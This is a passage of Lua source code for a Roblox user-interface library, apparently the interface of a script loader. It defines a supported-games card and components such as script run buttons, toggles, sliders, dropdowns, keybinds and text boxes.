	self.GamesById[placeId] = true
	if self.SupportTab then
		self:_BuildGameCard(placeId, nameOverride)
	end
end

function Window:_BuildGameCard(placeId, nameOverride)
	local theme = self.Theme
	local tab = self.SupportTab
	local isCurrent = placeId == game.PlaceId

	local row = tab:_CreateRow(62)
	table.insert(self.GameList, { Id = placeId, Row = row })
	row.LayoutOrder = isCurrent and -1 or (100 + #self.GameList)

	local thumb = create("Frame", {
		Name = "Thumb",
		Position = UDim2.fromOffset(10, 8),
		Size = UDim2.fromOffset(46, 46),
		BackgroundColor3 = theme.SurfaceLight,
		BorderSizePixel = 0,
		ClipsDescendants = true,
		Parent = row,
	})
	addCorner(thumb, 8)
	create("TextLabel", {
		Name = "Placeholder",
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		Text = "?",
		TextColor3 = theme.SubText,
		Font = Enum.Font.GothamBold,
		TextSize = 20,
		Parent = thumb,
	})
	local image = create("ImageLabel", {
		Name = "Image",
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		ScaleType = Enum.ScaleType.Crop,
		ImageTransparency = 1,
		Parent = thumb,
	})

	local nameLabel = create("TextLabel", {
		Name = "GameName",
		Position = UDim2.fromOffset(64, 11),
		Size = UDim2.new(1, -172, 0, 18),
		BackgroundTransparency = 1,
		Text = nameOverride or "Loading...",
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 13,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	create("TextLabel", {
		Name = "GameId",
		Position = UDim2.fromOffset(64, 31),
		Size = UDim2.new(1, -172, 0, 16),
		BackgroundTransparency = 1,
		Text = "ID: " .. tostring(placeId),
		TextColor3 = theme.SubText,
		Font = Enum.Font.Gotham,
		TextSize = 11,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})

	-- Visual support indicator (pill)
	local pillColor = isCurrent and theme.AccentLight or theme.Success
	local pill = create("Frame", {
		Name = "SupportBadge",
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -10, 0.5, 0),
		Size = UDim2.fromOffset(92, 22),
		BackgroundColor3 = pillColor,
		BackgroundTransparency = 0.85,
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(pill, UDim.new(1, 0))
	addStroke(pill, pillColor, 1, 0.5)
	local dot = create("Frame", {
		AnchorPoint = Vector2.new(0, 0.5),
		Position = UDim2.new(0, 8, 0.5, 0),
		Size = UDim2.fromOffset(6, 6),
		BackgroundColor3 = pillColor,
		BorderSizePixel = 0,
		Parent = pill,
	})
	addCorner(dot, UDim.new(1, 0))
	create("TextLabel", {
		Position = UDim2.fromOffset(18, 0),
		Size = UDim2.new(1, -22, 1, 0),
		BackgroundTransparency = 1,
		Text = isCurrent and "Current game" or "Supported",
		TextColor3 = pillColor,
		Font = Enum.Font.GothamBold,
		TextSize = 11,
		Parent = pill,
	})

	self:_UpdateSupportHeader()

	fetchGameInfo(placeId, function(info)
		if self._destroyed or not nameLabel.Parent then
			return
		end
		if not nameOverride then
			nameLabel.Text = info.Name
		end
		image.Image = info.Icon or ("rbxthumb://type=Asset&id=" .. tostring(placeId) .. "&w=150&h=150")
		self:Tween(image, TI.Medium, { ImageTransparency = 0 })
	end)
end

--==================================================================================================
-- Component registry (extensible) + native components
--==================================================================================================
function Library:RegisterComponent(name, builder)
	assert(type(name) == "string" and type(builder) == "function", "[Library] RegisterComponent(name, function)")
	self.Components[name] = builder

	Tab["Create" .. name] = function(tab, config)
		if tab.Window._destroyed then
			return nil
		end
		local ok, result = pcall(builder, tab, config or {})
		if not ok then
			warn(("[Library] Error creating component '%s': %s"):format(name, tostring(result)))
			tab.Window:Notify({ Title = "Component error", Content = tostring(result), Type = "Error", Duration = 6 })
			return nil
		end
		table.insert(tab.Elements, result)
		return result
	end
end

-- Shared helpers for components ------------------------------------------------------------------
local function safeCall(window, label, fn, ...)
	if type(fn) ~= "function" then
		return
	end
	local ok, err = pcall(fn, ...)
	if not ok then
		warn(("[Loader] Error in '%s': %s"):format(label, tostring(err)))
		window:Log("ERR " .. label .. ": " .. tostring(err), "Error")
		window:Notify({ Title = "Error in " .. label, Content = tostring(err), Type = "Error", Duration = 6 })
	end
end

local function rowHeightFor(description)
	return (type(description) == "string" and description ~= "") and 52 or 40
end

-- Name (+ optional description) on the left side of a row; rightReserve = pixels kept free on the right
local function addRowLabels(row, theme, name, description, rightReserve, leftOffset)
	local hasDescription = type(description) == "string" and description ~= ""
	leftOffset = leftOffset or 0
	local baseY = hasDescription and math.max(math.floor((row.Size.Y.Offset - 52) / 2), 0) or 0
	create("TextLabel", {
		Name = "RowName",
		Position = UDim2.fromOffset(12 + leftOffset, (hasDescription and 8 or 0) + baseY),
		Size = UDim2.new(1, -(rightReserve + leftOffset), 0, hasDescription and 18 or row.Size.Y.Offset),
		BackgroundTransparency = 1,
		Text = name,
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 13,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	if hasDescription then
		create("TextLabel", {
			Name = "RowDescription",
			Position = UDim2.fromOffset(12 + leftOffset, 28 + baseY),
			Size = UDim2.new(1, -(rightReserve + leftOffset), 0, 16),
			BackgroundTransparency = 1,
			Text = description,
			RichText = string.find(description, "<font", 1, true) ~= nil,
			TextColor3 = theme.SubText,
			Font = Enum.Font.Gotham,
			TextSize = 11,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			Parent = row,
		})
	end
	return hasDescription
end

-- Component: Script (name + description + favorite star + Run/Running/Executed button) -----------
Library:RegisterComponent("Script", function(tab, config)
	local window = tab.Window
	local theme = window.Theme
	local name = tostring(config.Name or "Script")
	local description = config.Description
	local hasDescription = type(description) == "string" and description ~= ""

	local callback = config.Callback
	if type(callback) ~= "function" then
		callback = function()
			error("Callback not defined for script '" .. name .. "'.")
		end
	end

	local row = tab:_CreateRow(rowHeightFor(description))
	local baseOrder = row.LayoutOrder
	addRowLabels(row, theme, name, description, 150)
	tab:_Index(row, name .. " " .. (hasDescription and description or ""))

	local button = create("TextButton", {
		Name = "RunButton",
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -10, 0.5, 0),
		Size = UDim2.fromOffset(88, 28),
		BackgroundColor3 = theme.Accent,
		AutoButtonColor = false,
		Text = "Run",
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 12,
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(button, 7)
	local fx = window:_AddButtonFx(button, theme.Accent, theme.AccentLight)

	-- Favorite star: favorites float to the top of the tab and are remembered in the config
	local star = create("TextButton", {
		Name = "Favorite",
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -106, 0.5, 0),
		Size = UDim2.fromOffset(26, 28),
		BackgroundColor3 = theme.SurfaceLight,
		AutoButtonColor = false,
		Text = "☆",
		TextColor3 = theme.SubText,
		Font = Enum.Font.GothamBold,
		TextSize = 15,
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(star, 7)
	window:_AddButtonFx(star, theme.SurfaceLight, theme.AccentDark)

	local function applyFavorite()
		local favorites = Config:Get("favorites", {})
		local isFavorite = favorites[name] == true
		star.Text = isFavorite and "★" or "☆"
		star.TextColor3 = isFavorite and theme.Warning or theme.SubText
		row.LayoutOrder = isFavorite and (baseOrder - 5000) or baseOrder
	end
	applyFavorite()

	window.Maid:Add(star.Activated:Connect(function()
		local favorites = Config:Get("favorites", {})
		if favorites[name] then
			favorites[name] = nil
		else
			favorites[name] = true
		end
		Config:Set("favorites", favorites)
		applyFavorite()
	end))

	local visuals = {
		Idle = { Text = "Run", Base = theme.Accent, Hover = theme.AccentLight },
		Running = { Text = "Running", Base = theme.AccentDark, Hover = theme.AccentDark },
		Done = { Text = "Executed", Base = theme.Success:Lerp(theme.Background, 0.35), Hover = theme.Success },
	}

	local component = { Name = name, State = "Idle", Instance = row, Button = button }

	function component:SetState(state)
		local visual = visuals[state]
		if not visual or window._destroyed then
			return
		end
		self.State = state
		button.Text = visual.Text
		fx.Base, fx.Hover = visual.Base, visual.Hover
		fx.Enabled = state == "Idle" or (state == "Done" and config.AllowRerun == true)
		fx.Refresh()
	end

	function component:Reset()
		if self.State ~= "Running" then
			self:SetState("Idle")
		end
	end

	function component:Run()
		if window._destroyed or self.State == "Running" then
			return
		end
		if self.State == "Done" and config.AllowRerun ~= true then
			return
		end
		self:SetState("Running")

		task.spawn(function()
			local startedAt = os.clock()
			local ok, err = pcall(callback)

			local remaining = MIN_RUNNING_TIME - (os.clock() - startedAt)
			if remaining > 0 then
				task.wait(remaining)
			end
			if window._destroyed then
				return
			end

			if ok then
				self:SetState("Done")
				window:Log("OK  " .. name, "Success")
				window:Notify({ Title = name, Content = "Script executed successfully!", Type = "Success", Duration = 3 })
				if config.AutoMinimize ~= false and Config:Get("autoMinimize", true) then
					task.delay(0.35, function()
						if not window._destroyed and not window.State.PopupOpen then
							window:Minimize()
						end
					end)
				end
			else
				self:SetState("Idle")
				warn(("[Loader] Error running '%s': %s"):format(name, tostring(err)))
				window:Log("ERR " .. name .. ": " .. tostring(err), "Error")
				window:Notify({ Title = "Error in " .. name, Content = tostring(err), Type = "Error", Duration = 6 })
			end
		end)
	end

	window.Maid:Add(button.Activated:Connect(function()
		component:Run()
	end))

	return component
end)

-- Component: Label (single line of text) ---------------------------------------------------------
Library:RegisterComponent("Label", function(tab, config)
	local theme = tab.Window.Theme
	local row = tab:_CreateRow(30)
	tab:_Index(row, "", true)
	local label = create("TextLabel", {
		Position = UDim2.fromOffset(12, 0),
		Size = UDim2.new(1, -24, 1, 0),
		BackgroundTransparency = 1,
		Text = tostring(config.Text or ""),
		TextColor3 = config.Color or theme.SubText,
		Font = Enum.Font.Gotham,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	local component = { Instance = row }
	function component:SetText(text, color)
		label.Text = tostring(text)
		if color then
			label.TextColor3 = color
		end
	end
	return component
end)

-- Component: Paragraph (wrapped multi-line text; the row grows with its content) ------------------
Library:RegisterComponent("Paragraph", function(tab, config)
	local theme = tab.Window.Theme
	local row = tab:_CreateRow(30)
	row.AutomaticSize = Enum.AutomaticSize.Y
	tab:_Index(row, "", true)
	addPadding(row, 7, 12, 7, 12)
	local label = create("TextLabel", {
		Size = UDim2.new(1, 0, 0, 0),
		AutomaticSize = Enum.AutomaticSize.Y,
		BackgroundTransparency = 1,
		Text = tostring(config.Text or ""),
		TextColor3 = config.Color or theme.SubText,
		Font = Enum.Font.Gotham,
		TextSize = config.TextSize or 12,
		TextWrapped = true,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextYAlignment = Enum.TextYAlignment.Top,
		Parent = row,
	})
	local component = { Instance = row }
	function component:SetText(text, color)
		label.Text = tostring(text)
		if color then
			label.TextColor3 = color
		end
	end
	return component
end)

-- Component: Section (small accent header that groups rows) --------------------------------------
Library:RegisterComponent("Section", function(tab, config)
	local theme = tab.Window.Theme
	tab._rowCount += 1
	local label = create("TextLabel", {
		Name = "Section",
		LayoutOrder = tab._rowCount,
		Size = UDim2.new(1, 0, 0, 20),
		BackgroundTransparency = 1,
		Text = string.upper(tostring(config.Text or "")),
		TextColor3 = theme.Accent,
		Font = Enum.Font.GothamBold,
		TextSize = 11,
		TextXAlignment = Enum.TextXAlignment.Left,
		Parent = tab.Page,
	})
	addPadding(label, 0, 0, 0, 4)
	tab:_Index(label, "", true)
	local component = { Instance = label }
	function component:SetText(text)
		label.Text = string.upper(tostring(text))
	end
	return component
end)

-- Component: Stat (name on the left, live value on the right) ------------------------------------
Library:RegisterComponent("Stat", function(tab, config)
	local theme = tab.Window.Theme
	local row = tab:_CreateRow(30)
	tab:_Index(row, tostring(config.Name or ""))

	create("TextLabel", {
		Name = "StatName",
		Position = UDim2.fromOffset(12, 0),
		Size = UDim2.new(0.45, -12, 1, 0),
		BackgroundTransparency = 1,
		Text = tostring(config.Name or "Stat"),
		TextColor3 = theme.SubText,
		Font = Enum.Font.GothamMedium,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	local value = create("TextLabel", {
		Name = "StatValue",
		AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.new(1, -12, 0, 0),
		Size = UDim2.new(0.55, -12, 1, 0),
		BackgroundTransparency = 1,
		Text = tostring(config.Value or "-"),
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Right,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})

	local component = { Instance = row }
	function component:SetValue(text, color)
		if not value.Parent then
			return
		end
		value.Text = tostring(text)
		value.TextColor3 = color or theme.Text
	end
	return component
end)

-- Component: Button (reusable action button; Callback runs in its own thread) --------------------
Library:RegisterComponent("Button", function(tab, config)
	local window = tab.Window
	local theme = window.Theme
	local name = tostring(config.Name or "Button")
	local description = config.Description
	local hasDescription = type(description) == "string" and description ~= ""
	local buttonText = tostring(config.ButtonText or "Run")

	local callback = config.Callback
	if type(callback) ~= "function" then
		callback = function()
			error("Callback not defined for button '" .. name .. "'.")
		end
	end

	local imageId = config.Image or config.Icon
	local hasImage = type(imageId) == "string" and imageId ~= ""
	local LOGO_SIZE = 46

	local row = tab:_CreateRow(hasImage and 62 or rowHeightFor(description))
	addRowLabels(row, theme, name, description, 112, hasImage and (LOGO_SIZE + 10) or 0)
	tab:_Index(row, name .. " " .. (hasDescription and description or ""))

	local button = create("TextButton", {
		Name = "ActionButton",
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -10, 0.5, 0),
		Size = UDim2.fromOffset(88, 28),
		BackgroundColor3 = theme.Accent,
		AutoButtonColor = false,
		Text = buttonText,
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 12,
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(button, 7)

	-- logo sits at the very start (left) of the row, the name / description come after it
	local logo
	if hasImage then
		logo = create("ImageLabel", {
			Name = "ButtonLogo",
			AnchorPoint = Vector2.new(0, 0.5),
			BackgroundTransparency = 1,
			Image = imageId,
			Size = UDim2.fromOffset(LOGO_SIZE, LOGO_SIZE),
			Position = UDim2.new(0, 10, 0.5, 0),
			ScaleType = Enum.ScaleType.Fit,
			Parent = row,
		})
		addCorner(logo, 10)
	end
	local fx = window:_AddButtonFx(button, theme.Accent, theme.AccentLight)

	local component = { Name = name, Busy = false, Instance = row, Button = button, Logo = logo }

	function component:SetText(text)
		buttonText = tostring(text)
		if not self.Busy then
			button.Text = buttonText
		end
	end

	function component:Click()
		if window._destroyed or self.Busy then
			return
		end
		self.Busy = true
		button.Text = "..."
		fx.Enabled = false
		fx.Base, fx.Hover = theme.AccentDark, theme.AccentDark
		fx.Refresh()

		task.spawn(function()
			local startedAt = os.clock()
			local ok, err = pcall(callback, self)

			local remaining = MIN_RUNNING_TIME - (os.clock() - startedAt)
			if remaining > 0 then
				task.wait(remaining)
			end
			if window._destroyed then
				return
			end

			self.Busy = false
			button.Text = buttonText
			fx.Enabled = true
			fx.Base, fx.Hover = theme.Accent, theme.AccentLight
			fx.Refresh()

			if not ok then
				warn(("[Loader] Error in button '%s': %s"):format(name, tostring(err)))
				window:Log("ERR " .. name .. ": " .. tostring(err), "Error")
				window:Notify({ Title = "Error in " .. name, Content = tostring(err), Type = "Error", Duration = 6 })
			end
		end)
	end

	window.Maid:Add(button.Activated:Connect(function()
		component:Click()
	end))

	return component
end)

-- Component: Toggle (on/off switch; Flag saves it in the config; Callback(state)) ----------------
-- If the saved/default value is true, Callback(true) is fired once right after creation.
Library:RegisterComponent("Toggle", function(tab, config)
	local window = tab.Window
	local theme = window.Theme
	local name = tostring(config.Name or "Toggle")
	local description = config.Description
	local hasDescription = type(description) == "string" and description ~= ""
	local flag = config.Flag

	local value = config.Default == true
	if flag then
		value = Config:Get(flag, value) == true
	end

	local row = tab:_CreateRow(rowHeightFor(description))
	addRowLabels(row, theme, name, description, 80)
	tab:_Index(row, name .. " " .. (hasDescription and description or ""))

	local track = create("TextButton", {
		Name = "Switch",
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -12, 0.5, 0),
		Size = UDim2.fromOffset(42, 22),
		BackgroundColor3 = value and theme.Accent or theme.SurfaceLight,
		AutoButtonColor = false,
		Text = "",
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(track, UDim.new(1, 0))
	addStroke(track, theme.AccentDark, 1, 0.4)
	local knob = create("Frame", {
		Name = "Knob",
		AnchorPoint = Vector2.new(0, 0.5),
		Position = value and UDim2.new(1, -20, 0.5, 0) or UDim2.new(0, 2, 0.5, 0),
		Size = UDim2.fromOffset(18, 18),
		BackgroundColor3 = theme.Text,
		BorderSizePixel = 0,
		Parent = track,
	})
	addCorner(knob, UDim.new(1, 0))

	local component = { Name = name, Value = value, Instance = row }

	function component:SetValue(state, silent)
		state = state == true
		if self.Value == state then
			return
		end
		self.Value = state
		window:Tween(track, TI.Fast, { BackgroundColor3 = state and theme.Accent or theme.SurfaceLight })
		window:Tween(knob, TI.Fast, { Position = state and UDim2.new(1, -20, 0.5, 0) or UDim2.new(0, 2, 0.5, 0) })
		if flag then
			Config:Set(flag, state)
		end
		if not silent then
			safeCall(window, name, config.Callback, state)
		end
	end

	window.Maid:Add(track.Activated:Connect(function()
		component:SetValue(not component.Value)
	end))

	if value and config.Callback then
		task.defer(safeCall, window, name, config.Callback, true)
	end

	return component
end)

-- Component: Slider (drag to choose a number; OnRelease = callback only when the finger lifts) ----
Library:RegisterComponent("Slider", function(tab, config)
	local window = tab.Window
	local theme = window.Theme
	local name = tostring(config.Name or "Slider")
	local min = tonumber(config.Min) or 0
	local max = tonumber(config.Max) or 100
	if max <= min then
		max = min + 1
	end
	local step = tonumber(config.Step) or 1
	local decimals = config.Decimals or (step < 1 and 2 or 0)
	local suffix = config.Suffix or ""
	local flag = config.Flag

	local function snap(v)
		v = math.clamp(tonumber(v) or min, min, max)
		if step > 0 then
			v = min + math.floor((v - min) / step + 0.5) * step
		end
		return math.clamp(math.floor(v * 10000 + 0.5) / 10000, min, max)
	end

	local value = snap(config.Default or min)
	if flag then
		value = snap(Config:Get(flag, value))
	end

	local row = tab:_CreateRow(50)
	tab:_Index(row, name)

	create("TextLabel", {
		Name = "SliderName",
		Position = UDim2.fromOffset(12, 6),
		Size = UDim2.new(1, -100, 0, 18),
		BackgroundTransparency = 1,
		Text = name,
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 13,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	local valueLabel = create("TextLabel", {
		Name = "SliderValue",
		AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.new(1, -12, 0, 6),
		Size = UDim2.fromOffset(80, 18),
		BackgroundTransparency = 1,
		Text = "",
		TextColor3 = theme.AccentLight,
		Font = Enum.Font.GothamBold,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Right,
		Parent = row,
	})

	local track = create("Frame", {
		Name = "Track",
		Position = UDim2.fromOffset(12, 34),
		Size = UDim2.new(1, -24, 0, 6),
		BackgroundColor3 = theme.SurfaceLight,
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(track, UDim.new(1, 0))
	local fill = create("Frame", {
		Name = "Fill",
		Size = UDim2.fromScale(0, 1),
		BackgroundColor3 = theme.Accent,
		BorderSizePixel = 0,
		Parent = track,
	})
	addCorner(fill, UDim.new(1, 0))
	local knob = create("Frame", {
		Name = "Knob",
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0, 0.5),
		Size = UDim2.fromOffset(14, 14),
		BackgroundColor3 = theme.Text,
		BorderSizePixel = 0,
		ZIndex = 2,
		Parent = track,
	})
	addCorner(knob, UDim.new(1, 0))
	-- Larger invisible hit area makes the slider easy to grab on touch screens
	local hit = create("TextButton", {
		Name = "Hit",
		Position = UDim2.fromOffset(12, 24),
		Size = UDim2.new(1, -24, 0, 24),
		BackgroundTransparency = 1,
		AutoButtonColor = false,
		Text = "",
		ZIndex = 3,
		Parent = row,
	})

	local component = { Name = name, Value = value, Instance = row }

	local function render()
		local alpha = (component.Value - min) / (max - min)
		fill.Size = UDim2.fromScale(alpha, 1)
		knob.Position = UDim2.fromScale(alpha, 0.5)
		valueLabel.Text = string.format("%." .. tostring(decimals) .. "f", component.Value) .. suffix
	end
	render()

	function component:SetValue(v, silent, dragging)
		v = snap(v)
		if v == self.Value then
			return
		end
		self.Value = v
		render()
		if flag then
			Config:Set(flag, v)
		end
		if not silent and not (config.OnRelease and dragging) then
			safeCall(window, name, config.Callback, v)
		end
	end

	local dragging, dragInput, changed = false, nil, false

	local function setFromX(x)
		local width = track.AbsoluteSize.X
		if width <= 0 then
			return
		end
		local alpha = math.clamp((x - track.AbsolutePosition.X) / width, 0, 1)
		local before = component.Value
		component:SetValue(min + (max - min) * alpha, false, true)
		if component.Value ~= before then
			changed = true
		end
	end

	window.Maid:Add(hit.InputBegan:Connect(function(input)
		if isPointerInput(input) then
			dragging, dragInput, changed = true, input, false
			setFromX(input.Position.X)
		end
	end))
	window.Maid:Add(UserInputService.InputChanged:Connect(function(input)
		if not dragging then
			return
		end
		local inputType = input.UserInputType
		if inputType == Enum.UserInputType.MouseMovement or (inputType == Enum.UserInputType.Touch and input == dragInput) then
			setFromX(input.Position.X)
		end
	end))
	window.Maid:Add(UserInputService.InputEnded:Connect(function(input)
		if not dragging then
			return
		end
		local inputType = input.UserInputType
		if inputType == Enum.UserInputType.MouseButton1 or (inputType == Enum.UserInputType.Touch and input == dragInput) then
			dragging = false
			if config.OnRelease and changed then
				safeCall(window, name, config.Callback, component.Value)
			end
		end
	end))

	return component
end)

-- Component: Dropdown (Options = table, or a function that returns a table each time it opens) ----
Library:RegisterComponent("Dropdown", function(tab, config)
	local window = tab.Window
	local theme = window.Theme
	local name = tostring(config.Name or "Dropdown")
	local flag = config.Flag
	local HEADER, ITEM_H, MAX_VISIBLE = 40, 26, 5

	local selected = config.Default
	if flag then
		selected = Config:Get(flag, selected)
	end

	local row = tab:_CreateRow(HEADER)
	row.ClipsDescendants = true
	tab:_Index(row, name)

	create("TextLabel", {
		Name = "DropdownName",
		Size = UDim2.new(0.45, -12, 0, HEADER),
		Position = UDim2.fromOffset(12, 0),
		BackgroundTransparency = 1,
		Text = name,
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 13,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})

	local selector = create("TextButton", {
		Name = "Selector",
		AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.new(1, -10, 0, 6),
		Size = UDim2.new(0.55, -10, 0, 28),
		BackgroundColor3 = theme.SurfaceLight,
		AutoButtonColor = false,
		Text = "",
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamMedium,
		TextSize = 12,
		TextTruncate = Enum.TextTruncate.AtEnd,
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(selector, 7)
	addPadding(selector, 0, 8, 0, 8)
	window:_AddButtonFx(selector, theme.SurfaceLight, theme.AccentDark)

	local list = create("ScrollingFrame", {
		Name = "Options",
		Position = UDim2.fromOffset(8, HEADER + 2),
		Size = UDim2.new(1, -16, 0, 0),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		ScrollBarThickness = 2,
		ScrollBarImageColor3 = theme.Accent,
		CanvasSize = UDim2.new(),
		AutomaticCanvasSize = Enum.AutomaticSize.Y,
		Parent = row,
	})
	create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 3), Parent = list })

	local component = { Name = name, Value = selected, Instance = row, IsOpen = false }

	local function displayText()
		if component.Value ~= nil then
			return tostring(component.Value)
		end
		return config.Placeholder or "Select..."
	end
	selector.Text = displayText()

	local function getOptions()
		local options = config.Options
		if type(options) == "function" then
			local ok, result = pcall(options)
			options = ok and result or {}
		end
		return type(options) == "table" and options or {}
	end

	local function rebuild()
		for _, child in ipairs(list:GetChildren()) do
			if not child:IsA("UIListLayout") then
				child:Destroy()
			end
		end
		local options = getOptions()
		if #options == 0 then
			create("TextLabel", {
				Size = UDim2.new(1, -6, 0, ITEM_H),
				BackgroundTransparency = 1,
				Text = "No options available",
				TextColor3 = theme.SubText,
				Font = Enum.Font.Gotham,
				TextSize = 12,
				Parent = list,
			})
		end
		for index, option in ipairs(options) do
			local button = create("TextButton", {
				LayoutOrder = index,
				Size = UDim2.new(1, -6, 0, ITEM_H),
				BackgroundColor3 = option == component.Value and theme.AccentDark or theme.SurfaceLight,
				AutoButtonColor = false,
				Text = tostring(option),
				TextColor3 = theme.Text,
				Font = Enum.Font.GothamMedium,
				TextSize = 12,
				TextTruncate = Enum.TextTruncate.AtEnd,
				BorderSizePixel = 0,
				Parent = list,
			})
			addCorner(button, 6)
			button.Activated:Connect(function()
				component:SetValue(option)
				component:Close()
			end)
		end
		return #options
	end

	function component:Open()
		if self.IsOpen or window._destroyed then
			return
		end
		self.IsOpen = true
		local count = rebuild()
		local listHeight = math.max(math.min(count, MAX_VISIBLE), 1) * (ITEM_H + 3)
		list.Size = UDim2.new(1, -16, 0, listHeight)
		window:Tween(row, TI.Medium, { Size = UDim2.new(1, 0, 0, HEADER + 2 + listHeight + 8) })
	end

	function component:Close()
		if not self.IsOpen then
			return
		end
		self.IsOpen = false
		window:Tween(row, TI.Medium, { Size = UDim2.new(1, 0, 0, HEADER) })
	end

	function component:SetValue(option, silent)
		self.Value = option
		selector.Text = displayText()
		if flag then
			Config:Set(flag, option)
		end
		if not silent then
			safeCall(window, name, config.Callback, option)
		end
	end

	function component:SetOptions(options)
		config.Options = options
		if self.IsOpen then
			rebuild()
		end
	end

	window.Maid:Add(selector.Activated:Connect(function()
		if component.IsOpen then
			component:Close()
		else
			component:Open()
		end
	end))

	return component
end)

-- Component: Keybind (click, then press a key; Escape cancels; saved as the key's name) ----------
Library:RegisterComponent("Keybind", function(tab, config)
	local window = tab.Window
	local theme = window.Theme
	local name = tostring(config.Name or "Keybind")
	local description = config.Description
	local hasDescription = type(description) == "string" and description ~= ""
	local flag = config.Flag

	local default = config.Default
	if typeof(default) == "EnumItem" then
		default = default.Name
	end
	local keyName = tostring(default or "None")
	if flag then
		keyName = tostring(Config:Get(flag, keyName))
	end

	local row = tab:_CreateRow(rowHeightFor(description))
	addRowLabels(row, theme, name, description, 124)
	tab:_Index(row, name .. " " .. (hasDescription and description or ""))

	local button = create("TextButton", {
		Name = "KeyButton",
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -10, 0.5, 0),
		Size = UDim2.fromOffset(100, 28),
		BackgroundColor3 = theme.SurfaceLight,
		AutoButtonColor = false,
		Text = keyName,
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 12,
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(button, 7)
	addStroke(button, theme.AccentDark, 1, 0.3)
	window:_AddButtonFx(button, theme.SurfaceLight, theme.AccentDark)

	local component = { Name = name, Key = keyName, Instance = row }
	local capturing, connection = false, nil

	local function stopCapture()
		if connection then
			connection:Disconnect()
			connection = nil
		end
		capturing = false
		button.Text = component.Key
		-- small delay so the key that was just bound does not also trigger its own action
		task.delay(0.15, function()
			window._rebinding = false
		end)
	end
	window.Maid:Add(function()
		if connection then
			connection:Disconnect()
		end
	end)

	function component:SetKey(newKey, silent)
		self.Key = tostring(newKey)
		button.Text = self.Key
		if flag then
			Config:Set(flag, self.Key)
		end
		if not silent then
			safeCall(window, name, config.Callback, self.Key)
		end
	end

	window.Maid:Add(button.Activated:Connect(function()
		if capturing then
			return
		end
		capturing = true
		window._rebinding = true
		button.Text = "Press a key..."
		connection = UserInputService.InputBegan:Connect(function(input)
			if input.UserInputType ~= Enum.UserInputType.Keyboard then
				return
			end
			local key = input.KeyCode
			stopCapture()
			if key ~= Enum.KeyCode.Escape then
				component:SetKey(key.Name)
			end
		end)
		task.delay(8, function()
			if capturing then
				stopCapture()
			end
		end)
	end))

	return component
end)

-- Component: Textbox (name + input; Callback(text, enterPressed) when it loses focus) -------------
Library:RegisterComponent("Textbox", function(tab, config)
	local window = tab.Window
	local theme = window.Theme
	local name = tostring(config.Name or "Textbox")

	local row = tab:_CreateRow(40)
	tab:_Index(row, name)

	create("TextLabel", {
		Name = "TextboxName",
		Position = UDim2.fromOffset(12, 0),
		Size = UDim2.new(0.35, -12, 1, 0),
		BackgroundTransparency = 1,
		Text = name,
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 13,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	local box = create("TextBox", {
		Name = "Input",
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -10, 0.5, 0),
		Size = UDim2.new(0.65, -20, 0, 28),
		BackgroundColor3 = theme.SurfaceLight,
		Text = tostring(config.Text or ""),
		PlaceholderText = config.Placeholder or "Type here...",
		PlaceholderColor3 = theme.SubText,
		TextColor3 = theme.Text,
		Font = Enum.Font.Gotham,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Left,
